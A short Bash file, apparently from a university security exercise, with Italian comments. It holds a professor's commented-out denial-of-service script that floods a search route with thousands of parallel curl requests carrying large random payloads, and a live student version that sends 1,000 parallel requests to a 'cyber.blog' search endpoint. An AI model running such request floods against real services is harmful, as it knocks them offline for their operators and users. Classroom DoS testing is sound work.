#!/bin/bash
# CODICE FORNITO DAL PROFESSORE
# # URL della rotta da attaccare
# URL="http://external.user:8000/articles/search"

# # Generare un grande payload casuale
# LARGE_PAYLOAD=$(head -c 100000 < /dev/urandom | base64)

# # Numero di richieste da inviare
# NUM_REQUESTS=5000

# # Funzione per eseguire la richiesta
# send_request() {
#     curl -G "$URL" --data-urlencode "query=$LARGE_PAYLOAD" > /dev/null 2>&1
# }

# echo "Inizio attacco DoS simulato..."

# # Loop per inviare tante richieste
# for ((i=1; i<=NUM_REQUESTS; i++))
# do
#     send_request &
#     echo "Richiesta $i inviata"
# done

# echo "Attacco DoS simulato completato!"

# CODICE PERSONALE CON AIUTO DI CHATGPT
#!/bin/bash

URL="http://cyber.blog:8000/article/search?q=test"

for i in {1..1000}
do
  curl -s $URL > /dev/null &
done

wait
echo "Attacco completato"

